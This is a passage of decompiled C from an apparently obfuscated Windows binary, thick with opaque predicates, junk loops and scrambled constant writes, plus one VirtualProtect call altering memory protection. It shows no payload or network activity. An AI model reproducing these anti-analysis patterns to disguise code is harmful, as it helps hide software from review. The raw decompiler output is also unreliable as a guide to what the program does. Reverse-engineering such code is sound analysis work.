              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0xb2217f0;
              uVar15 = (*puVar17 ^ 0xe9868746) * -0x61c8864f;
              uVar15 = uVar15 ^ uVar15 >> 7;
              *pdVar21 = (double)(int)uVar15;
              *puVar17 = (uint)(longlong)*pdVar21;
              puVar24[lVar11 + lVar10 + lVar9] = 0x27;
              puVar24[lVar11 + lVar10 + lVar9 + 1] = 0x19;
              puVar24[lVar11 + lVar10 + lVar9 + 2] = 0x5a;
              puVar24[lVar11 + lVar10 + lVar9 + 3] = 0xc;
              uVar35 = CONCAT44(uVar15,uVar15);
              *(undefined8 *)(puVar24 + lVar11 + lVar10 + lVar9 + -8) = 0x14005caf0;
              lVar12 = FUN_1400a69b0();
              puVar26 = puVar24 + -lVar12 + lVar11 + lVar10 + lVar9;
              *(undefined8 *)(puVar24 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
            puStack_298 = &LAB_14005cb10;
          }
        }
        uVar30 = (uint)&local_45;
        uVar15 = local_4c ^ uVar30 ^ 0xf96413bd;
        uVar16 = DAT_1400c3820 + (uVar15 * 0x50e35980 ^ uVar15 * 0x58a1c6b3 >> 0xd);
        bVar14 = (byte)DAT_1400c3820 ^ (byte)&local_45;
        bVar13 = bVar14 & 0x1f;
        bVar14 = bVar14 & 0x1f;
        bVar38 = (ulonglong)
                 (((local_4c << bVar13 | local_4c >> 0x20 - bVar13) ^ local_4c >> 0xd) * -0xa68813f)
                 % 0xffd ==
                 (ulonglong)
                 (((local_4c << bVar14 | local_4c >> 0x20 - bVar14) ^ local_4c >> 0xd) * -0x6e357b11
                 ) % 0xffd;
        uVar15 = local_4c + 0xfcb6d010 ^ 0x9b55fe3;
        uVar20 = local_4c + 0xfcb6d010 ^ 0x9b55fe3;
        if (((local_4c ^ uVar30 ^ 0x184ad) * -0x566d5885 >> 0x13 & 1) == 0) {
          bVar38 = bVar38 && (uVar15 * 0x1c7f9800 | uVar15 * -0xafc700d >> 0x15) ==
                             (uVar20 * 0x1c7f9800 | uVar20 * -0xafc700d >> 0x15);
        }
        uVar15 = local_4c + 0x899cd541 ^ 0x686e098f;
        uVar20 = local_4c + 0x899cd541 ^ 0x686e098f;
        puVar25 = puVar26;
        DAT_1400c3820 = uVar16;
        if (!(bool)((bVar38 | ((local_4c ^ 0x26325cdb) * 0x2daed280 ^
                              (local_4c ^ 0x26325cdb) * -0x17a4a25b >> 0xd) ==
                              ((local_4c ^ 0x26325cdb) * 0x2daed280 ^
                              (local_4c ^ 0x26325cdb) * -0x17a4a25b >> 0xd) + 1) &
                   (bVar38 | (uVar15 * -0x69198800 | uVar15 * -0x1e0d2331 >> 0x15) ==
                             (uVar20 * -0x69198800 | uVar20 * -0x1e0d2331 >> 0x15)))) {
          *(undefined8 *)(puVar26 + -8) = 0x14005ccbf;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar26 + lVar9);
          *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005cccf;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
          *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005ccdf;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0xd579508c;
          uVar15 = (*puVar17 ^ 0x603d073d) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar26[lVar11 + lVar10 + lVar9] = 6;
          puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x79;
          puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x27;
          puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x52;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005cd39;
          lVar12 = FUN_1400a69b0();
          puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x3061e985;
        uVar16 = uVar15 + 0xb4794a8b;
        uStack_1a4 = (uVar16 + (uVar15 ^ uVar16) * -0x4b86b575 >> 4 & 1) == 0;
        if (!(bool)uStack_1a4) {
          puStack_318 = &LAB_14005cda9;
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_1a8 = 0;
        }
        local_5c = (int)&local_5c + 0x39d394fd;
        aDStack_264[0] = 0;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x37fcda38;
        uStack_1ac = ((uVar15 * -0x788b8580 ^ uVar15 * -0x58f1170b >> 0xd) >> 0x12 & 1) == 0;
        if (!(bool)uStack_1ac) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_1b0 = 0;
        }
        uStack_1b4 = ((local_44 ^ (uint)&local_45 ^ 0x711bdb9d) * 0x2526f680 >> 0x1e & 1) == 0;
        puVar26 = puVar25;
        if (!(bool)uStack_1b4) {
          uVar20 = (uint)&local_45;
          uVar15 = local_4c ^ uVar20 ^ 0x3e67121b;
          uVar32 = ((ulonglong)local_4c +
                   (ulonglong)
                   (uVar15 + 0x3a3004f + (uVar15 ^ uVar15 + 0x3a3004f) * 0x3a3004f & 0x3ff) * 0xfb)
                   * 0x1a;
          uVar33 = ((ulonglong)local_4c +
                   (ulonglong)
                   (((local_4c ^ uVar20) + 0xed8e1b7e ^ 0x6579de2d) * -0x77083aad >> 0x15 & 0x3ff) *
                   0xfb) * 0x17;
          bVar38 = (uVar32 + uVar33) % 0xfb == (uVar32 % 0xfb + uVar33 % 0xfb) % 0xfb;
          uVar15 = local_4c ^ 0xfb805886;
          uVar16 = local_4c ^ 0xfb805886;
          if (((local_4c ^ uVar20 ^ 0x536f) * -0x483a919f >> 0xe & 1) == 0) {
            bVar38 = bVar38 && uVar15 + 0x575a447f + (uVar15 ^ uVar15 + 0x575a447f) * 0x575a447f ==
                               uVar16 + 0x575a447f + (uVar16 ^ uVar16 + 0x575a447f) * 0x575a447f;
          }
          uVar15 = local_4c + 0x1b620127 ^ 0xc536eef9;
          uVar16 = local_4c + 0x1b620127 ^ 0xc536eef9;
          if (!(bool)((bVar38 | (uVar15 * -0x58810800 | uVar15 * -0x21ab1021 >> 0x15) ==
                                (uVar16 * -0x58810800 | uVar16 * -0x21ab1021 >> 0x15) + 1) &
                     (bVar38 | ((local_4c ^ 0x2a116fbb) * -0x19f33780 ^
                               (local_4c ^ 0x2a116fbb) * 0x3cc1991 >> 0xd) ==
                               ((local_4c ^ 0x2a116fbb) * -0x19f33780 ^
                               (local_4c ^ 0x2a116fbb) * 0x3cc1991 >> 0xd)))) {
            *(undefined8 *)(puVar25 + -8) = 0x14005d152;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar25 + lVar9);
            *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005d162;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
            *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005d172;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0x5f216333;
            uVar15 = (*puVar17 ^ 0x4c21adaf) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar25[lVar11 + lVar10 + lVar9] = 0x47;
            puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x73;
            puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x3c;
            puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x53;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005d1cc;
            lVar12 = FUN_1400a69b0();
            puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_1b8 = 0;
        }
        local_58[0] = (int)local_58 + 0x5410a53b;
        uVar33 = (ulonglong)DStack_23c;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x4afed396;
        uVar16 = uVar15 + 0x11bb7db3;
        if ((uVar16 + (uVar15 ^ uVar16) * 0x11bb7db3 >> 0x19 & 1) != 0) {
          puStack_2f8 = &LAB_14005d340;
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0x53fa3b39;
        uVar16 = uVar15 + 0xe2f1c020;
        uStack_1c4 = (uVar16 + (uVar15 ^ uVar16) * -0x1d0e3fdf >> 8 & 1) == 0;
        if (!(bool)uStack_1c4) {
          uVar32 = (ulonglong)(((uint)&local_45 & 3) + 1);
          uVar15 = 0;
          puVar25 = puVar26;
          do {
            uVar16 = (uint)&local_45;
            iVar36 = local_4c + uVar16;
            iVar6 = local_4c * local_4c;
            iVar37 = uVar16 * uVar16;
            bVar38 = iVar36 * iVar36 * iVar36 * iVar36 * iVar36 ==
                     iVar6 * iVar6 * local_4c + iVar37 * iVar37 * uVar16 +
                     iVar6 * iVar6 * uVar16 * 5 + iVar6 * local_4c * iVar37 * 10 +
                     iVar6 * iVar37 * uVar16 * 10 + local_4c * iVar37 * iVar37 * 5;
            uVar16 = local_4c ^ uVar16 ^ 0xf4796e70;
            if ((uVar16 + 0x9939424e + (uVar16 ^ uVar16 + 0x9939424e) * -0x66c6bdb1 >> 6 & 1) == 0)
            {
              bVar38 = bVar38 && ((local_4c ^ 0xb91d150) * 0x33348480 ^
                                 (local_4c ^ 0xb91d150) * -0x4b9996f7 >> 0xd) ==
                                 ((local_4c ^ 0xb91d150) * 0x33348480 ^
                                 (local_4c ^ 0xb91d150) * -0x4b9996f7 >> 0xd);
            }
            uVar16 = local_4c ^ 0x9244206d;
            uVar20 = local_4c ^ 0x9244206d;
            puVar26 = puVar25;
            if (!(bool)((bVar38 | uVar16 + 0x741eafb1 + (uVar16 ^ uVar16 + 0x741eafb1) * 0x741eafb1
                                  == uVar20 + 0x741eafb2 +
                                     (uVar20 ^ uVar20 + 0x741eafb1) * 0x741eafb1) &
                       (bVar38 | ((local_4c ^ 0xa694b8b1) * 0x26fd7b80 ^
                                 (local_4c ^ 0xa694b8b1) * 0x664dfaf7 >> 0xd) ==
                                 ((local_4c ^ 0xa694b8b1) * 0x26fd7b80 ^
                                 (local_4c ^ 0xa694b8b1) * 0x664dfaf7 >> 0xd)))) {
              *(undefined8 *)(puVar25 + -8) = 0x14005d5f3;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)(puVar25 + lVar9);
              *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005d603;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
              *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005d613;
              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0x6c55c3bc;
              uVar16 = (*puVar17 ^ 0xa9388465) * -0x61c8864f;
              uVar16 = uVar16 ^ uVar16 >> 7;
              *pdVar21 = (double)(int)uVar16;
              *puVar17 = (uint)(longlong)*pdVar21;
              puVar25[lVar11 + lVar10 + lVar9] = 0x38;
              puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x79;
              puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x3b;
              puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x1f;
              uVar35 = CONCAT44(uVar16,uVar16);
              *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005d66f;
              lVar12 = FUN_1400a69b0();
              puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
              *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
            uVar15 = uVar15 + 1;
            uStack_1c8 = uVar15 < (uint)uVar32;
            puVar25 = puVar26;
          } while ((bool)uStack_1c8);
          uStack_1c8 = 0;
        }
        SVar22 = SStack_248;
        local_58[0] = (int)local_58 + 0x302e4a1b;
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xff73e40a;
        uVar16 = uVar15 + 0x219a60d5;
        uStack_1cc = (uVar16 + (uVar15 ^ uVar16) * 0x219a60d5 >> 9 & 1) == 0;
        puVar25 = puVar26;
        if (!(bool)uStack_1cc) {
          uVar16 = (uint)&local_45;
          uVar15 = local_4c ^ uVar16 ^ 0x8770d022;
          uVar20 = local_4c ^ uVar16 ^ 0x8770d022;
          bVar38 = (uVar15 * -0x466b3280 ^ uVar15 * -0x6e8cd665 >> 0xd) ==
                   (uVar20 * -0x466b3280 ^ uVar20 * -0x6e8cd665 >> 0xd);
          uVar15 = local_4c ^ uVar16 ^ 0xeaed942;
          if ((uVar15 + 0x6be7411 + (uVar15 ^ uVar15 + 0x6be7411) * 0x6be7411 >> 9 & 1) == 0) {
            bVar38 = bVar38 && ((local_4c ^ 0x118a9e0d) * -0x48e4e080 ^
                               (local_4c ^ 0x118a9e0d) * 0x5f6e363f >> 0xd) ==
                               ((local_4c ^ 0x118a9e0d) * -0x48e4e080 ^
                               (local_4c ^ 0x118a9e0d) * 0x5f6e363f >> 0xd);
          }
          uVar15 = local_4c + 0xaae064b0 ^ 0x41d74869;
          uVar16 = local_4c + 0xaae064b0 ^ 0x41d74869;
          if (!(bool)((bVar38 | (uVar15 * -0x46993800 | uVar15 * -0x14c8d327 >> 0x15) ==
                                (uVar16 * -0x46993800 | uVar16 * -0x14c8d327 >> 0x15) + 1) &
                     (bVar38 | ((local_4c ^ 0xdf0e072d) * -0x3b910d80 ^
                               (local_4c ^ 0xdf0e072d) * 0x4b88dde5 >> 0xd) ==
                               ((local_4c ^ 0xdf0e072d) * -0x3b910d80 ^
                               (local_4c ^ 0xdf0e072d) * 0x4b88dde5 >> 0xd)))) {
            *(undefined8 *)(puVar26 + -8) = 0x14005d8a8;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar26 + lVar9);
            *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005d8b8;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
            *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005d8c8;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0xd356b0b5;
            uVar15 = (*puVar17 ^ 0x41262703) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar26[lVar11 + lVar10 + lVar9] = 0x75;
            puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x78;
            puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x77;
            puVar26[lVar11 + lVar10 + lVar9 + 3] = 8;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005d922;
            lVar12 = FUN_1400a69b0();
            puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
            *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          puStack_2f0 = &LAB_14005d9e3;
        }
        flNewProtect = (DWORD)uVar33;
        if (((local_44 ^ (uint)&local_45 ^ 0xaabef5e9) * 0x71578980 >> 0x1b & 1) != 0) {
          uVar32 = (ulonglong)(((uint)&local_45 & 3) + 1);
          uVar15 = 0;
          puVar26 = puVar25;
          do {
            uVar30 = (uint)&local_45;
            uVar16 = local_4c ^ uVar30 ^ 0x679d44d1;
            uVar20 = local_4c ^ uVar30 ^ 0x9a6d8d4b;
            uVar34 = (((ulonglong)&local_45 & 0xffffffff) +
                     (ulonglong)((uVar16 * -0x7a662a80 ^ uVar16 * 0x730b33ab >> 0xd) & 0x3ff) *
                     0xffd) * 0x17;
            uVar18 = ((ulonglong)local_4c +
                     (ulonglong)((uVar20 * -0x1560cb80 ^ uVar20 * 0x79d53e69 >> 0xd) & 0x3ff) *
                     0xffd) * 0x1c;
            bVar38 = (uVar34 + uVar18) % 0xffd == (uVar34 % 0xffd + uVar18 % 0xffd) % 0xffd;
            if ((((local_4c ^ uVar30) + 0x6c85f835 ^ 0x2033d9) * -0x3f5a3413 >> 0x18 & 1) == 0) {
              bVar38 = bVar38 && ((local_4c ^ 0xb01dde69) * -0x5ebd7080 ^
                                 (local_4c ^ 0xb01dde69) * -0x68bd7ae1 >> 0xd) ==
                                 ((local_4c ^ 0xb01dde69) * -0x5ebd7080 ^
                                 (local_4c ^ 0xb01dde69) * -0x68bd7ae1 >> 0xd);
            }
            uVar16 = local_4c ^ 0x1ae03295;
            uVar20 = local_4c ^ 0x1ae03295;
            uVar30 = local_4c + 0xeffb7088 ^ 0xddb655c6;
            uVar28 = local_4c + 0xeffb7088 ^ 0xddb655c6;
            puVar25 = puVar26;
            if (!(bool)((bVar38 | uVar16 + 0x4ce0c93e + (uVar16 ^ uVar16 + 0x4ce0c93e) * 0x4ce0c93f
                                  == uVar20 + 0x4ce0c93f +
                                     (uVar20 ^ uVar20 + 0x4ce0c93e) * 0x4ce0c93f) &
                       (bVar38 | (uVar30 * 0x692a7800 | uVar30 * 0x324d254f >> 0x15) ==
                                 (uVar28 * 0x692a7800 | uVar28 * 0x324d254f >> 0x15)))) {
              *(undefined8 *)(puVar26 + -8) = 0x14005dc72;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)(puVar26 + lVar9);
              *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005dc82;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
              *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005dc92;
              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0x8aeecc81;
              uVar16 = (*puVar17 ^ 0xaeca135b) * -0x61c8864f;
              uVar16 = uVar16 ^ uVar16 >> 7;
              *pdVar21 = (double)(int)uVar16;
              *puVar17 = (uint)(longlong)*pdVar21;
              puVar26[lVar11 + lVar10 + lVar9] = 0x19;
              puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x4d;
              puVar26[lVar11 + lVar10 + lVar9 + 2] = 5;
              puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x53;
              uVar35 = CONCAT44(uVar16,uVar16);
              *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005dcec;
              lVar12 = FUN_1400a69b0();
              puVar25 = puVar26 + -lVar12 + lVar11 + lVar10 + lVar9;
              *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
            flNewProtect = (DWORD)uVar33;
            uVar15 = uVar15 + 1;
            uStack_1d8 = uVar15 < (uint)uVar32;
            puVar26 = puVar25;
          } while ((bool)uStack_1d8);
          uStack_1d8 = 0;
        }
        pFVar8 = pFStack_250;
        local_68 = (int)&local_68 + 0x4940fcbd;
        pcStack_3a8 = VirtualProtect_exref;
        *(undefined8 *)(puVar25 + -0x28) = 0x14005dd94;
        VirtualProtect(pFVar8,SVar22,flNewProtect,aDStack_264);
        iVar6 = (uint)&local_45 * 0x9e37;
        uVar16 = iVar6 + 0x1e66;
        uVar15 = iVar6 + 0x68f3;
        bVar38 = ((uVar16 ^ (uVar16 & 0xffff) >> 7) * 0xf301 + 0xf743 & 0xffff) ==
                 ((uVar15 ^ (uVar15 & 0xffff) >> 7) * 0xf301 + 0xf404 & 0xffff);
        uVar15 = local_4c + 0x7d9e075a ^ 0xbf2e8627;
        uVar16 = local_4c + 0x7d9e075a ^ 0xbf2e8627;
        if ((((local_4c ^ (uint)&local_45) + 0xd38feca7 ^ 0x284d) * 0x58275800 >> 0xd & 1) == 0) {
          bVar38 = bVar38 && (uVar15 * -0x7bf41800 | uVar15 * -0x3d4f7e83 >> 0x15) ==
                             (uVar16 * -0x7bf41800 | uVar16 * -0x3d4f7e83 >> 0x15);
        }
        uVar15 = local_4c + 0xc560e2ff ^ 0x5758be9f;
        uVar16 = local_4c + 0xc560e2ff ^ 0x5758be9f;
        puVar26 = puVar25;
        if (!(bool)((bVar38 | ((local_4c ^ 0x4ba3d284) * -0x55739180 ^
                              (local_4c ^ 0x4ba3d284) * -0xeaae723 >> 0xd) ==
                              ((local_4c ^ 0x4ba3d284) * -0x55739180 ^
                              (local_4c ^ 0x4ba3d284) * -0xeaae723 >> 0xd) + 1) &
                   (bVar38 | (uVar15 * -0x3d1cf800 | uVar15 * -0x6dc7a39f >> 0x15) ==
                             (uVar16 * -0x3d1cf800 | uVar16 * -0x6dc7a39f >> 0x15)))) {
          *(undefined8 *)(puVar25 + -8) = 0x14005df08;
          lVar9 = FUN_1400a69b0();
          lVar9 = -lVar9;
          puVar17 = (uint *)(puVar25 + lVar9);
          *(undefined8 *)(puVar25 + lVar9 + -8) = 0x14005df18;
          lVar10 = FUN_1400a69b0();
          lVar10 = -lVar10;
          pdVar21 = (double *)(puVar25 + lVar10 + lVar9);
          *(undefined8 *)(puVar25 + lVar10 + lVar9 + -8) = 0x14005df28;
          lVar11 = FUN_1400a69b0();
          lVar11 = -lVar11;
          *puVar17 = 0x7af2294d;
          uVar15 = (*puVar17 ^ 0x2836e910) * -0x61c8864f;
          uVar15 = uVar15 ^ uVar15 >> 7;
          *pdVar21 = (double)(int)uVar15;
          *puVar17 = (uint)(longlong)*pdVar21;
          puVar25[lVar11 + lVar10 + lVar9] = 0x47;
          puVar25[lVar11 + lVar10 + lVar9 + 1] = 0x25;
          puVar25[lVar11 + lVar10 + lVar9 + 2] = 0x31;
          puVar25[lVar11 + lVar10 + lVar9 + 3] = 0x65;
          uVar35 = CONCAT44(uVar15,uVar15);
          *(undefined8 *)(puVar25 + lVar11 + lVar10 + lVar9 + -8) = 0x14005df82;
          lVar12 = FUN_1400a69b0();
          puVar26 = puVar25 + -lVar12 + lVar11 + lVar10 + lVar9;
          *(undefined8 *)(puVar25 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
        }
        uStack_1dc = ((local_44 ^ (uint)&local_45 ^ 0x4974770c) * 0x1c3b0480 >> 0x13 & 1) == 0;
        if (!(bool)uStack_1dc) {
          puStack_320 = &LAB_14005dfec;
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          puStack_2b0 = &LAB_14005e04a;
          uStack_1e0 = 0;
        }
        uStack_1e4 = ((local_44 ^ (uint)&local_45 ^ 0x181d80a7) * 0x3247ec5 >> 0xd & 1) == 0;
        puVar27 = (undefined8 *)puVar26;
        if (!(bool)uStack_1e4) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
            uStack_1e8 = uVar15 < ((uint)&local_45 & 3) + 1;
          } while ((bool)uStack_1e8);
          uVar20 = (uint)&local_45;
          uVar15 = local_4c ^ uVar20 ^ 0x9c9c5b8e;
          lVar9 = (ulonglong)local_4c +
                  (ulonglong)
                  (((local_4c ^ uVar20) + 0xdb7933f0 ^ 0x3881ef80) * -0x1c07238f >> 0x15 & 0x3ff) *
                  0x1fd;
          uVar33 = ((ulonglong)local_4c +
                   (ulonglong)
                   (uVar15 + 0x3ddd107c + (uVar15 ^ uVar15 + 0x3ddd107c) * 0x3ddd107d & 0x3ff) *
                   0x1fd) * 0x1e;
          uVar32 = uVar33 % 0x1fd + lVar9 * 2 + ((ulonglong)(lVar9 * 2) / 0x1fd) * -0x1fd;
          auVar4._8_8_ = 0;
          auVar4._0_8_ = uVar32;
          bVar38 = (uVar33 + lVar9 * 2) % 0x1fd ==
                   uVar32 + SUB168(auVar4 * ZEXT816(0x80c121b28bd1bb),8) * -0x1fd;
          uVar15 = local_4c ^ 0xbbf361bf;
          uVar16 = local_4c ^ 0xbbf361bf;
          uVar20 = local_4c ^ uVar20 ^ 0xb9bffbf8;
          if ((uVar20 + 0x9197a726 + (uVar20 ^ uVar20 + 0x9197a726) * -0x6e6858d9 >> 5 & 1) == 0) {
            bVar38 = bVar38 && uVar15 + 0xded36c8 + (uVar15 ^ uVar15 + 0xded36c8) * 0xded36c9 ==
                               uVar16 + 0xded36c8 + (uVar16 ^ uVar16 + 0xded36c8) * 0xded36c9;
          }
          if (!(bool)((bVar38 | ((local_4c ^ 0xa7cc131b) * 0x44af2480 ^
                                (local_4c ^ 0xa7cc131b) * 0x2e895e49 >> 0xd) ==
                                ((local_4c ^ 0xa7cc131b) * 0x44af2480 ^
                                (local_4c ^ 0xa7cc131b) * 0x2e895e49 >> 0xd) + 1) &
                     (bVar38 | ((local_4c ^ 0xace2533a) * -0xfcd3980 ^
                               (local_4c ^ 0xace2533a) * 0x15e0658d >> 0xd) ==
                               ((local_4c ^ 0xace2533a) * -0xfcd3980 ^
                               (local_4c ^ 0xace2533a) * 0x15e0658d >> 0xd)))) {
            *(undefined8 *)(puVar26 + -8) = 0x14005e322;
            lVar9 = FUN_1400a69b0();
            lVar9 = -lVar9;
            puVar17 = (uint *)(puVar26 + lVar9);
            *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005e332;
            lVar10 = FUN_1400a69b0();
            lVar10 = -lVar10;
            pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
            *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005e342;
            lVar11 = FUN_1400a69b0();
            lVar11 = -lVar11;
            *puVar17 = 0xc7f4dcd7;
            uVar15 = (*puVar17 ^ 0xe8e2f71e) * -0x61c8864f;
            uVar15 = uVar15 ^ uVar15 >> 7;
            *pdVar21 = (double)(int)uVar15;
            *puVar17 = (uint)(longlong)*pdVar21;
            puVar26[lVar11 + lVar10 + lVar9] = 5;
            puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x1f;
            puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x7c;
            puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x72;
            uVar35 = CONCAT44(uVar15,uVar15);
            *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005e39c;
            lVar12 = FUN_1400a69b0();
            puVar27 = (undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9);
            *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
          }
        }
        uVar33 = uStack_270;
        local_60 = (int)&local_60 + 0x573f6375;
        if (BStack_268 != 0) {
          if (((local_44 ^ (uint)&local_45 ^ 0x5069354f) * -0x43a9a2c5 >> 0x13 & 1) != 0) {
            uVar15 = 0;
            do {
              uVar15 = uVar15 + 1;
            } while (uVar15 < ((uint)&local_45 & 3) + 1);
            uStack_1f0 = 0;
          }
          local_6c = (int)&local_6c + 0xe88277c1;
          puStack_2e0 = &LAB_14005e56d;
          uVar15 = local_44 ^ (uint)&local_45 ^ 0x8f727554;
          uVar16 = uVar15 + 0x29180e05;
          uStack_1f4 = (uVar16 + (uVar15 ^ uVar16) * 0x29180e05 >> 0x13 & 1) == 0;
          if (!(bool)uStack_1f4) {
            uVar15 = 0;
            do {
              uVar15 = uVar15 + 1;
            } while (uVar15 < ((uint)&local_45 & 3) + 1);
            uStack_1f8 = 0;
          }
          uVar15 = local_44 ^ (uint)&local_45 ^ 0x75bd0fc6;
          uVar16 = uVar15 + 0x73d58a01;
          puVar26 = (undefined1 *)puVar27;
          if ((uVar16 + (uVar15 ^ uVar16) * 0x73d58a01 >> 0x17 & 1) != 0) {
            uVar15 = local_4c + 0xb89be531 ^ 0x2e986c45;
            uVar16 = local_4c + 0xb89be531 ^ 0x2e986c45;
            bVar38 = (uVar15 * 0x1c4ba800 | uVar15 * -0x69fc768b >> 0x15) ==
                     (uVar16 * 0x1c4ba800 | uVar16 * -0x69fc768b >> 0x15);
            uVar15 = local_4c ^ 0xe76e9564;
            uVar16 = local_4c ^ 0xe76e9564;
            if ((((local_4c ^ (uint)&local_45) + 0x710f7d59 ^ 0x8fa0f) * 0x3c3ab800 >> 0x19 & 1) ==
                0) {
              bVar38 = bVar38 && uVar15 + 0x71a63dff + (uVar15 ^ uVar15 + 0x71a63dff) * 0x71a63dff
                                 == uVar16 + 0x71a63dff +
                                    (uVar16 ^ uVar16 + 0x71a63dff) * 0x71a63dff;
            }
            uVar15 = local_4c ^ 0x7171f564;
            uVar16 = local_4c ^ 0x7171f564;
            uVar20 = local_4c + 0x66b9d2dc ^ 0xe6d80af6;
            uVar30 = local_4c + 0x66b9d2dc ^ 0xe6d80af6;
            if (!(bool)((bVar38 | uVar15 + 0xef9c0992 + (uVar15 ^ uVar15 + 0xef9c0992) * -0x1063f66d
                                  == uVar16 + 0xef9c0993 +
                                     (uVar16 ^ uVar16 + 0xef9c0992) * -0x1063f66d) &
